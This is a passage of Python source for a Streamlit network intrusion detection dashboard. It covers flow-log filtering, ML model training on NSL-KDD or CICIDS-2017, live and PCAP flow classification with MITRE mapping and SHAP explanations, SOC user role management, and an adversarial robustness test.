        df_logs = st.session_state.get("live_logs_df", gen_logs(15))
    else:
        # Filters
        fc1, fc2, fc3, fc4 = st.columns(4)
        with fc1: proto_f  = st.selectbox("Protocol",["All","TCP","UDP","ICMP","DNS","HTTPS"])
        with fc2: action_f = st.selectbox("Action",  ["All","ALLOW","BLOCK","MONITOR"])
        with fc3: n_rows   = st.slider("Rows", 10, 200, 50)
        with fc4: st.text_input("Search IP", placeholder="192.168.x.x")

        df_logs = gen_logs(n_rows)
        if proto_f  != "All": df_logs = df_logs[df_logs["Protocol"] == proto_f]
        if action_f != "All": df_logs = df_logs[df_logs["Action"]   == action_f]

    rows_html = ""
    for _, r in df_logs.iterrows():
        flag_color = {
            "ALLOW":"badge-safe","BLOCK":"badge-block","MONITOR":"badge-warn"
        }.get(r["Action"],"badge-normal")
        rows_html += f"""<tr>
          <td style="color:{TEXT_SEC};font-family:monospace">{r['Time']}</td>
          <td class="monospace">{r['Source IP']}</td>
          <td class="monospace">{r['Dest IP']}</td>
          <td style="color:{CYAN}">{r['Protocol']}</td>
          <td style="color:{TEXT_SEC}">{r['Port']}</td>
          <td style="color:{TEXT_PRI}">{r['Bytes']}</td>
          <td>{action_badge(r['Action'])}</td>
          <td style="color:{TEXT_SEC}">{r['Flags']}</td>
        </tr>"""

    st.markdown(f"""
    <div class="panel">
      <div style="display:flex;justify-content:space-between;margin-bottom:12px;">
        <span class="panel-title" style="margin:0">📋 Network Flow Logs ({len(df_logs)} rows)</span>
        <span style="font-size:0.72rem;color:{CYAN};cursor:pointer;">⬇ Export CSV</span>
      </div>
      <div style="overflow-x:auto;max-height:600px;overflow-y:auto;">
        <table class="log-table">
          <thead><tr>
            <th>Time</th><th>Source IP</th><th>Dest IP</th>
            <th>Protocol</th><th>Port</th><th>Bytes</th>
            <th>Action</th><th>Flags</th>
          </tr></thead>
          <tbody>{rows_html}</tbody>
        </table>
      </div>
    </div>""", unsafe_allow_html=True)


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: TRAIN MODELS
# ══════════════════════════════════════════════════════════════════════════════
elif page == "🧠  Train Models":
    top_nav("Train ML Models", "Configure, train, and save intrusion detection classifiers")

    nsl_ready    = (DATA_DIR / "KDDTrain+.txt").exists() and (DATA_DIR / "KDDTest+.txt").exists()
    cicids_ready = (DATA_DIR / "cicids2017").exists() and len(list((DATA_DIR / "cicids2017").glob("*.csv"))) > 0

    if not nsl_ready and not cicids_ready:
        st.markdown(f"""
        <div class="panel" style="border-color:{RED};text-align:center;padding:40px;">
          <div style="font-size:2rem;">⚠️</div>
          <div style="font-size:1rem;font-weight:600;color:{RED};margin:10px 0;">Dataset Not Found</div>
          <div style="color:{TEXT_SEC};font-size:0.85rem;">
            Place NSL-KDD files in <span style="color:{CYAN};font-family:monospace;">data/raw/</span>
            or CICIDS-2017 CSVs in <span style="color:{CYAN};font-family:monospace;">data/raw/cicids2017/</span>
          </div>
        </div>""", unsafe_allow_html=True)
        st.stop()

    col_cfg, col_run = st.columns([4, 5])
    with col_cfg:
        st.markdown(f'<div class="panel"><div class="panel-title">⚙️ Configuration</div>', unsafe_allow_html=True)
        dataset_choice = st.selectbox("Dataset", ["NSL-KDD", "CICIDS-2017"])
        sample_pct = 100
        if dataset_choice == "CICIDS-2017":
            if not cicids_ready:
                st.warning(
                    "CICIDS-2017 CSVs are not in `data/raw/cicids2017/` yet. "
                    "Switch to **NSL-KDD** (already downloaded) or place the Kaggle CSVs in `data/raw/cicids2017/`."
                )
            sample_pct = st.slider("CICIDS-2017 Sample % (for faster training)", 5, 100, 20)
        mode    = st.selectbox("Classification Mode", ["multiclass","binary"])
        balance = st.selectbox("Class Imbalance Handling", ["None","SMOTE","Undersample"])
        models_sel = st.multiselect("Select Models to Train",
            ["Logistic Regression","Decision Tree","Random Forest",
             "SVM","KNN","XGBoost","AdaBoost","Gradient Boosting"],
            default=["Decision Tree","Random Forest","XGBoost"])
        tune_hp = st.checkbox("Hyperparameter Tuning (RandomizedSearchCV)", value=False)
        train_ae = st.checkbox("Train Zero-Day Autoencoder (Unsupervised)", value=True)
        skip_dl = st.checkbox("Skip Deep Learning (LSTM/MLP)", value=True)
        st.markdown("</div>", unsafe_allow_html=True)

    with col_run:
        st.markdown(f'<div class="panel"><div class="panel-title">📊 Training Results</div>', unsafe_allow_html=True)
        csv_path = RESULTS_DIR / "model_comparison.csv"
        if csv_path.exists():
            df_res = pd.read_csv(csv_path, index_col=0)
            fig = go.Figure(go.Bar(
                x=df_res.index,
                y=df_res.get("Accuracy", df_res.iloc[:,0]),
                marker=dict(color=CYAN, opacity=0.8),
                hovertemplate="<b>%{x}</b>: %{y:.4f}<extra></extra>"
            ))
            apply_theme(fig, height=220, yaxis=dict(range=[0,1], gridcolor=BORDER))
            st.plotly_chart(fig, use_container_width=True, config={"displayModeBar":False})
        else:
            st.markdown(f'<div style="color:{TEXT_SEC};text-align:center;padding:40px;">No training results yet</div>', unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)

    if st.button("🚀 Start Training Pipeline", type="primary", use_container_width=True):
        if dataset_choice == "CICIDS-2017" and not cicids_ready:
            st.error(
                "❌ No CICIDS-2017 CSV files found in `data/raw/cicids2017/`. "
                "Please select **NSL-KDD** above (already downloaded) or add the Kaggle CSV files first."
            )
            st.stop()
        if dataset_choice == "NSL-KDD" and not nsl_ready:
            st.error("❌ NSL-KDD files (`KDDTrain+.txt`, `KDDTest+.txt`) not found in `data/raw/`.")
            st.stop()
        name_map = {
            "Logistic Regression":"logistic_regression","Decision Tree":"decision_tree",
            "Random Forest":"random_forest","SVM":"svm","KNN":"knn",
            "XGBoost":"xgboost","AdaBoost":"adaboost","Gradient Boosting":"gradient_boosting"
        }
        from src.preprocessing.data_loader import load_nsl_kdd, load_cicids2017, map_labels
        from src.preprocessing.preprocessor import NIDSPreprocessor
        from src.models.classical_models import ClassicalModels
        from src.models.ensemble_models import EnsembleModels
        from src.evaluation.evaluator import ModelEvaluator

        with st.spinner("⏳ Loading & preprocessing data..."):
            ds_key = "cicids2017" if dataset_choice == "CICIDS-2017" else "nsl_kdd"
            if ds_key == "cicids2017":
                frac = None if sample_pct == 100 else sample_pct / 100.0
                df_tr, df_te = load_cicids2017(sample_frac=frac)
            else:
                df_tr, df_te = load_nsl_kdd()
            df_tr = map_labels(df_tr, mode=mode, dataset=ds_key)
            df_te = map_labels(df_te, mode=mode, dataset=ds_key)
            prep = NIDSPreprocessor()
            bal = None if balance == "None" else balance.lower()
            X_tr, X_te, y_tr, y_te = prep.fit_transform(df_tr, df_te, handle_imbalance=bal)
            class_names = prep.get_class_names()
            MODELS_DIR.mkdir(parents=True, exist_ok=True)
            joblib.dump(prep, MODELS_DIR / "preprocessor.pkl")

        CLASSICAL = {"logistic_regression","decision_tree","random_forest","svm","knn"}
        ENSEMBLE  = {"xgboost","adaboost","gradient_boosting"}
        evaluator = ModelEvaluator(class_names=class_names)
        classical = ClassicalModels()
        ensemble  = EnsembleModels()
        all_res   = {}
        prog = st.progress(0)
        stat = st.empty()
        total = len(models_sel)

        for i, disp_name in enumerate(models_sel):
            name = name_map[disp_name]
            stat.markdown(f'<div style="color:{CYAN};font-size:0.85rem;">⏳ Training {disp_name}… ({i+1}/{total})</div>',
                          unsafe_allow_html=True)
            try:
                if name in CLASSICAL:
                    if tune_hp and name in ("decision_tree", "random_forest", "knn"):
                        grids = {
                            "decision_tree": {"max_depth": [6, 10, 15, None], "min_samples_split": [2, 5]},
                            "random_forest": {"n_estimators": [50, 100], "max_depth": [10, 15, None]},
                            "knn": {"n_neighbors": [3, 5, 7]},
                        }
                        classical.randomized_search_tune(name, X_tr, y_tr, grids[name], n_iter=4)
                    else:
                        classical.build_model(name); classical.train(name, X_tr, y_tr)
                    y_pred = classical.predict(name, X_te); classical.save_model(name)
                else:
                    ensemble.build_all(); ensemble.train(name, X_tr, y_tr)
                    y_pred = ensemble.predict(name, X_te); ensemble.save_model(name)
                m = evaluator.evaluate(name, y_te, y_pred)
                all_res[name] = m
                stat.markdown(f'<div style="color:{GREEN};font-size:0.85rem;">✅ {disp_name} → Acc: {m["Accuracy"]:.4f} | F1: {m["F1-Score"]:.4f}</div>',
                               unsafe_allow_html=True)
            except Exception as e:
                st.error(f"❌ {disp_name}: {e}")
            prog.progress((i+1)/total)

        if train_ae:
            try:
                from src.models.deep_learning import AutoencoderModel
                normal_idx = next((idx for idx, c in enumerate(class_names) if str(c).lower() == "normal"), 0)
                X_norm = X_tr[y_tr == normal_idx]
                ae = AutoencoderModel(n_features=X_tr.shape[1])
                thresh = ae.train(X_norm)
                ae.save()
                st.info(f"🧠 Zero-Day Autoencoder ({ae.backend}) trained & saved | Threshold MSE: {thresh:.5f}")
            except Exception as e:
                st.warning(f"Autoencoder training skipped: {e}")

        RESULTS_DIR.mkdir(parents=True, exist_ok=True)
        pd.DataFrame(all_res).T.to_csv(RESULTS_DIR/"model_comparison.csv")
        st.success("✅ Training complete! Results saved.")

        df_show = pd.DataFrame(all_res).T
        st.dataframe(df_show.style.highlight_max(color="#0D2A18"), use_container_width=True)


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: LIVE PREDICT
# ══════════════════════════════════════════════════════════════════════════════
elif page == "🔍  Live Predict":
    top_nav("Live Traffic Prediction", "Classify a network flow in real-time")

    avail = [p.stem for p in MODELS_DIR.glob("*.pkl") if p.stem not in ("preprocessor", "autoencoder_zeroday")]
    if not avail:
        st.markdown(f'<div class="panel" style="border-color:{RED};text-align:center;padding:30px;color:{RED};">No trained models found. Go to 🧠 Train Models first.</div>',
                    unsafe_allow_html=True)
        st.stop()

    if not (MODELS_DIR/"preprocessor.pkl").exists():
        st.error("Preprocessor not found. Re-run training from GUI."); st.stop()

    sel_model = st.selectbox("🤖 Select Trained Model", [m.replace("_"," ").title() for m in avail])
    tab_manual, tab_pcap = st.tabs(["📝 Manual Flow Input", "📁 PCAP / PCAPNG Analysis (Wireshark)"])

    with tab_manual:
        col_sel, col_res = st.columns([5, 4])

        with col_sel:
            st.markdown(f'<div class="panel"><div class="panel-title">📝 Network Flow Input</div>', unsafe_allow_html=True)

            with st.form("pred_form"):
                r1, r2, r3 = st.columns(3)
                with r1:
                    duration      = st.number_input("Duration (s)", 0, 60000, 0)
                    protocol_type = st.selectbox("Protocol", ["tcp","udp","icmp"])
                    service       = st.selectbox("Service",  ["http","ftp","smtp","ssh","domain","telnet","other"])
                    flag          = st.selectbox("Flag",     ["SF","S0","REJ","RSTO","SH","RSTR"])
                    src_bytes     = st.number_input("Src Bytes", 0, 10_000_000, 215)
                    dst_bytes     = st.number_input("Dst Bytes", 0, 10_000_000, 45076)
                with r2:
                    land          = st.selectbox("Land",         [0,1])
                    wrong_frag    = st.number_input("Wrong Frags",  0, 100, 0)
                    urgent        = st.number_input("Urgent",       0, 100, 0)
                    logged_in     = st.selectbox("Logged In",    [0,1])
                    root_shell    = st.selectbox("Root Shell",   [0,1])
                    su_attempted  = st.selectbox("SU Attempted", [0,1])
                with r3:
                    count         = st.number_input("Count (2s)", 0, 512, 1)
                    srv_count     = st.number_input("Srv Count",  0, 512, 1)
                    serror_rate   = st.slider("SYN Err Rate",  0.0, 1.0, 0.0)
                    rerror_rate   = st.slider("REJ Err Rate",  0.0, 1.0, 0.0)
                    same_srv_rate = st.slider("Same Srv Rate", 0.0, 1.0, 1.0)
                    dst_host_cnt  = st.number_input("Dst Host Cnt", 0, 255, 100)

                submitted = st.form_submit_button("🔍 Classify Traffic", type="primary", use_container_width=True)
            st.markdown("</div>", unsafe_allow_html=True)

        with col_res:
            st.markdown(f'<div class="panel" style="min-height:400px;"><div class="panel-title">🎯 Prediction Result</div>',
                        unsafe_allow_html=True)
            if submitted:
                @st.cache_resource
                def _load(nm):
                    m   = joblib.load(MODELS_DIR/f"{nm}.pkl")
                    pre = joblib.load(MODELS_DIR/"preprocessor.pkl")
                    return m, pre

                model_key = sel_model.lower().replace(" ","_")
                ml, prep  = _load(model_key)

                inp = {
                    "duration":duration,"protocol_type":protocol_type,"service":service,
                    "flag":flag,"src_bytes":src_bytes,"dst_bytes":dst_bytes,
                    "land":land,"wrong_fragment":wrong_frag,"urgent":urgent,
                    "hot":0,"num_failed_logins":0,"logged_in":logged_in,
                    "num_compromised":0,"root_shell":root_shell,"su_attempted":su_attempted,
                    "num_root":0,"num_file_creations":0,"num_shells":0,
                    "num_access_files":0,"num_outbound_cmds":0,
                    "is_host_login":0,"is_guest_login":0,
                    "count":count,"srv_count":srv_count,
                    "serror_rate":serror_rate,"srv_serror_rate":0.0,
                    "rerror_rate":rerror_rate,"srv_rerror_rate":0.0,
                    "same_srv_rate":same_srv_rate,"diff_srv_rate":0.0,
                    "srv_diff_host_rate":0.0,"dst_host_count":dst_host_cnt,
                    "dst_host_srv_count":dst_host_cnt,"dst_host_same_srv_rate":1.0,
                    "dst_host_diff_srv_rate":0.0,"dst_host_same_src_port_rate":0.0,
                    "dst_host_srv_diff_host_rate":0.0,"dst_host_serror_rate":0.0,
                    "dst_host_srv_serror_rate":0.0,"dst_host_rerror_rate":0.0,
                    "dst_host_srv_rerror_rate":0.0,
                }
                X = prep.transform(pd.DataFrame([inp]))
                enc   = ml.predict(X)[0]
                label = prep.target_encoder.inverse_transform([enc])[0]
                is_ok = label.lower() == "normal"
                clr   = GREEN if is_ok else RED
                icon  = "✅" if is_ok else "🚨"

                st.markdown(f"""
                <div style="text-align:center;padding:30px 20px;
                     background:{'rgba(0,229,160,0.08)' if is_ok else 'rgba(255,77,77,0.08)'};
                     border:2px solid {clr}; border-radius:10px; margin-bottom:16px;">
                  <div style="font-size:3rem;">{icon}</div>
                  <div style="font-size:1.5rem;font-weight:700;color:{clr};margin:8px 0;">{label}</div>
                  <div style="font-size:0.8rem;color:{TEXT_SEC};">
                    {'Traffic classified as NORMAL — no threat detected' if is_ok else 'INTRUSION DETECTED — potential attack traffic!'}
                  </div>
                </div>""", unsafe_allow_html=True)

                # ── MITRE ATT&CK Mapping & SQLite Audit Log ──────────────────────
                from src.utils.mitre_mapping import get_mitre_info
                from src.utils.audit_db import log_event
                mitre = get_mitre_info(label)
                conf_val = float(ml.predict_proba(X)[0].max()) if hasattr(ml, "predict_proba") else 1.0
                log_event(
                    username=st.session_state.get("auth_user", "admin"),
                    event_type="PREDICTION",
                    source_ip="Manual-Flow",
                    prediction=str(label),
                    confidence=conf_val,
                    mitre_id=mitre["technique_id"],
                    action_taken="ALLOW" if is_ok else "ALERT",
                )
                if not is_ok:
                    st.markdown(
                        f'<div style="padding:10px 12px;background:{CARD_ALT};border-left:3px solid {ORANGE};'
                        f'border-radius:6px;font-size:0.78rem;margin-bottom:10px;">'
                        f'<b>🎯 MITRE ATT&amp;CK:</b> <span style="color:{CYAN}">{mitre["technique_id"]}</span> · '
                        f'{mitre["technique"]} ({mitre["tactic"]})<br>'
                        f'<b>🛡️ Mitigation:</b> {mitre["mitigation"]}</div>',
                        unsafe_allow_html=True,
                    )

                if hasattr(ml, "predict_proba"):
                    proba   = ml.predict_proba(X)[0]
                    classes = prep.get_class_names()
                    fig = go.Figure(go.Bar(
                        x=proba, y=classes, orientation="h",
                        marker=dict(color=[GREEN if c.lower()=="normal" else RED for c in classes]),
                        text=[f"{v:.1%}" for v in proba], textposition="outside",
                        textfont=dict(color=TEXT_SEC, size=10),
                        hovertemplate="%{y}: %{x:.3f}<extra></extra>"
                    ))
                    apply_theme(fig, height=220,
                        title=dict(text="Confidence Scores", font=dict(color=TEXT_PRI,size=11), x=0),
                        xaxis=dict(range=[0,1.1], showgrid=False, showticklabels=False))
                    st.plotly_chart(fig, use_container_width=True, config={"displayModeBar":False})

                # ── Explainable AI (SHAP) ─────────────────────────────────────────
                try:
                    from src.utils.explainer import explain_prediction
                    df_exp = explain_prediction(ml, X, int(enc), top_n=8)
                    st.markdown(f'<div class="panel-title" style="margin-top:12px;">🧠 Explainable AI (SHAP Top Reasons)</div>',
                                unsafe_allow_html=True)
                    fig_exp = go.Figure(go.Bar(
                        x=df_exp["Contribution"], y=df_exp["Feature"], orientation="h",
                        marker=dict(color=[RED if v >= 0 else CYAN for v in df_exp["Contribution"]]),
                        text=[f"{v:+.3f}" for v in df_exp["Contribution"]], textposition="outside",
                        textfont=dict(color=TEXT_SEC, size=9),
                    ))
                    apply_theme(fig_exp, height=220,
                        title=dict(text=f"Why {label} was predicted", font=dict(color=TEXT_PRI, size=11), x=0))
                    st.plotly_chart(fig_exp, use_container_width=True, config={"displayModeBar": False})
                    top_f = df_exp.iloc[0]
                    st.caption(f"Top driver: `{top_f['Feature']}` (scaled={top_f['Value']}, SHAP={top_f['Contribution']:+.4f})")
                except Exception as e:
                    st.caption(f"XAI explanation unavailable: {e}")

                # ── Zero-Day Autoencoder Check ────────────────────────────────────
                ae_path = MODELS_DIR / "autoencoder_zeroday.pkl"
                if ae_path.exists():
                    from src.models.deep_learning import AutoencoderModel
                    ae = AutoencoderModel.load(str(ae_path))
                    err = float(ae.reconstruction_error(X)[0])
                    is_zd = err > ae.threshold
                    st.markdown(
                        f'<div style="font-size:0.78rem;padding:8px 12px;border-radius:6px;'
                        f'background:{CARD_ALT};border:1px solid {RED if is_zd else GREEN};">'
                        f'🧬 Zero-Day Autoencoder MSE: <b>{err:.4f}</b> (threshold {ae.threshold:.4f}) → '
                        f'<b style="color:{RED if is_zd else GREEN}">{"ZERO-DAY ANOMALY" if is_zd else "Normal Pattern"}</b>'
                        f'</div>',
                        unsafe_allow_html=True,
                    )
            else:
                st.markdown(f"""
                <div style="text-align:center;padding:60px 20px;color:{TEXT_SEC};">
                  <div style="font-size:3rem;margin-bottom:12px;">🛡️</div>
                  <div>Fill in the network flow details and click <strong style="color:{CYAN}">Classify Traffic</strong></div>
                </div>""", unsafe_allow_html=True)
            st.markdown("</div>", unsafe_allow_html=True)

    with tab_pcap:
        st.caption("Upload a Wireshark `.pcap` / `.pcapng` capture or generate a sample capture to extract flows and classify intrusions.")
        up_col, btn_col = st.columns([3, 1])
        with up_col:
            pcap_file = st.file_uploader("Upload .pcap or .pcapng file", type=["pcap", "pcapng"])
        with btn_col:
            st.markdown("<div style='height:28px'></div>", unsafe_allow_html=True)
            use_sample_pcap = st.button("🧪 Test Sample PCAP", use_container_width=True)

        pkts = None
        if pcap_file is not None:
            import tempfile
            with tempfile.NamedTemporaryFile(delete=False, suffix=f"_{pcap_file.name}") as tmp:
                tmp.write(pcap_file.getvalue())
                tmp_path = tmp.name
            from src.utils.live_sniffer import parse_pcap_file
            pkts = parse_pcap_file(tmp_path)
        elif use_sample_pcap:
            from scapy.all import IP, TCP, UDP
            pkts = [
                IP(src="192.168.1.15", dst="10.0.0.5") / TCP(sport=44210, dport=80, flags="SA"),
                IP(src="185.23.44.12", dst="10.0.0.5") / TCP(sport=51000, dport=22, flags="S"),
                IP(src="185.23.44.12", dst="10.0.0.5") / TCP(sport=51001, dport=23, flags="S"),
                IP(src="10.0.0.25", dst="8.8.8.8") / UDP(sport=53211, dport=53),
            ]

        if pkts is not None:
            try:
                from src.utils.live_sniffer import packets_to_flows
                from src.utils.mitre_mapping import get_mitre_info
                df_feat, df_meta = packets_to_flows(pkts)
                if df_feat.empty:
                    st.warning("No IP flows found in capture.")
                else:
                    model_key = sel_model.lower().replace(" ", "_")
                    ml_p = joblib.load(MODELS_DIR / f"{model_key}.pkl")
                    pr_p = joblib.load(MODELS_DIR / "preprocessor.pkl")
                    preds = pr_p.target_encoder.inverse_transform(ml_p.predict(pr_p.transform(df_feat)))
                    df_meta["Prediction"] = preds
                    df_meta["MITRE ID"] = [get_mitre_info(p)["technique_id"] for p in preds]

                    n_atk = sum(1 for p in preds if str(p).lower() != "normal")
                    k1, k2, k3, k4 = st.columns(4)
                    k1.metric("Total Packets", len(pkts))
                    k2.metric("Extracted Flows", len(df_meta))
                    k3.metric("Normal Flows", len(df_meta) - n_atk)
                    k4.metric("Attacks Detected", n_atk)

                    st.dataframe(df_meta, use_container_width=True)
                    st.download_button(
                        "⬇ Download PCAP Results CSV",
                        data=df_meta.to_csv(index=False).encode("utf-8"),
                        file_name="pcap_predictions.csv",
                        mime="text/csv",
                    )
            except Exception as e:
                st.error(f"PCAP analysis error: {e}")


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: SETTINGS
# ══════════════════════════════════════════════════════════════════════════════
elif page == "⚙️  Settings":
    top_nav("Settings", "Configure NIDS dashboard preferences")

    col1, col2 = st.columns(2)
    with col1:
        st.markdown(f'<div class="panel"><div class="panel-title">🔧 General Settings</div>', unsafe_allow_html=True)
        st.selectbox("Default Classification Mode", ["Multiclass (5 classes)","Binary (Normal/Attack)"])
        st.selectbox("Default Model", ["Random Forest","XGBoost","Decision Tree"])
        st.slider("Log Refresh Rate (seconds)", 5, 120, 30)
        st.slider("Dashboard Auto-Refresh (seconds)", 10, 300, 60)
        st.toggle("Enable Real-time Simulation", value=True)
        st.toggle("Show Confidence Scores", value=True)
        st.markdown("</div>", unsafe_allow_html=True)

    with col2:
        st.markdown(f'<div class="panel"><div class="panel-title">📁 Data & Model Paths</div>', unsafe_allow_html=True)
        st.text_input("Dataset Directory",   str(DATA_DIR))
        st.text_input("Models Directory",    str(MODELS_DIR))
        st.text_input("Reports Directory",   str(RESULTS_DIR))
        st.markdown(f'<div class="panel-title" style="margin-top:16px">📦 Installed Models</div>', unsafe_allow_html=True)
        for p in MODELS_DIR.glob("*.pkl"):
            if p.stem != "preprocessor":
                size = f"{p.stat().st_size/1024:.1f} KB"
                st.markdown(f'<div style="display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid {BORDER};font-size:0.8rem;"><span style="color:{CYAN};">✓ {p.stem}</span><span style="color:{TEXT_SEC};">{size}</span></div>',
                            unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)

    # ── SOC User & 3-Tier Role Management (L3 Admin) ──────────────────────────
    from src.utils.audit_db import SOC_ROLES, create_user, list_users, update_user_role, delete_user
    st.markdown(f'<div class="panel"><div class="panel-title">👥 SOC User &amp; 3-Tier Role Management</div>',
                unsafe_allow_html=True)
    uc1, uc2 = st.columns([5, 5])
    with uc1:
        st.markdown("**Create New SOC User**")
        new_u = st.text_input("New Username", placeholder="e.g. nancy_l2", key="new_u")
        new_p = st.text_input("New Password", type="password", key="new_p")
        new_r = st.selectbox("Assign SOC Tier Role", SOC_ROLES, key="new_r")
        if st.button("➕ Create User", key="crt_u_btn", use_container_width=True):
            ok_u, msg_u = create_user(new_u, new_p, new_r, created_by=st.session_state.get("auth_user", "admin"))
            st.success(msg_u) if ok_u else st.error(msg_u)
    with uc2:
        st.markdown("**Existing SOC Users & Role Assignment**")
        df_users = list_users()
        st.dataframe(df_users, use_container_width=True, height=140)
        if not df_users.empty:
            m_u = st.selectbox("Select User", df_users["username"].tolist(), key="mod_u")
            m_r = st.selectbox("New Role", SOC_ROLES, key="mod_r")
            b_u1, b_u2 = st.columns(2)
            with b_u1:
                if st.button("Update Role", key="upd_r_btn", use_container_width=True):
                    ok_r, msg_r = update_user_role(m_u, m_r, updated_by=st.session_state.get("auth_user", "admin"))
                    st.success(msg_r) if ok_r else st.error(msg_r)
            with b_u2:
                if st.button("Delete User", key="del_u_btn", use_container_width=True):
                    ok_d, msg_d = delete_user(m_u, deleted_by=st.session_state.get("auth_user", "admin"))
                    st.info(msg_d) if ok_d else st.error(msg_d)
    st.markdown("</div>", unsafe_allow_html=True)

    # ── Adversarial Robustness Testing ────────────────────────────────────────
    st.markdown(f'<div class="panel"><div class="panel-title">🛡️ Adversarial Robustness Testing (Evasion Resistance)</div>',
                unsafe_allow_html=True)
    avail_adv = [p.stem for p in MODELS_DIR.glob("*.pkl") if p.stem not in ("preprocessor", "autoencoder_zeroday")]
    if not avail_adv or not (MODELS_DIR / "preprocessor.pkl").exists():
        st.caption("Train a model first to run adversarial robustness testing.")
    else:
        ac1, ac2 = st.columns([2, 1])
        with ac1: adv_model = st.selectbox("Model to Test", avail_adv, key="adv_m")
        with ac2: adv_eps   = st.slider("Perturbation Epsilon", 0.05, 1.0, 0.2, 0.05)
        if st.button("🧪 Run Evasion Robustness Test", key="adv_btn"):
            from src.utils.dns_tls_inspector import test_adversarial_robustness
            from src.preprocessing.data_loader import load_nsl_kdd, map_labels
            with st.spinner("Testing evasion perturbations..."):
                _, df_te = load_nsl_kdd()
                df_te = map_labels(df_te.head(500), mode="multiclass")
                pr_a = joblib.load(MODELS_DIR / "preprocessor.pkl")
                ml_a = joblib.load(MODELS_DIR / f"{adv_model}.pkl")
                X_a = pr_a.transform(df_te)
                y_a = pr_a.target_encoder.transform(df_te["label"])
                ares = test_adversarial_robustness(ml_a, X_a, y_a, epsilon=adv_eps)
            m1, m2, m3 = st.columns(3)
            m1.metric("Clean Accuracy", f"{ares['clean_accuracy']:.2%}")
            m2.metric("Adversarial Accuracy", f"{ares['adversarial_accuracy']:.2%}", f"-{ares['accuracy_drop']:.2%}")
            m3.metric("Robustness Score", f"{ares['robustness_pct']}%")
    st.markdown("</div>", unsafe_allow_html=True)

    st.markdown(f"""
    <div class="panel" style="margin-top:0;border-color:{CYAN};text-align:center;padding:16px;">
      <div style="font-size:0.75rem;color:{TEXT_SEC};">
        🛡️ NIDS Dashboard · Intelligent Network Intrusion Detection Using Machine Learning ·
        Dataset: NSL-KDD · Built with Streamlit + Plotly + scikit-learn
      </div>
    </div>""", unsafe_allow_html=True)
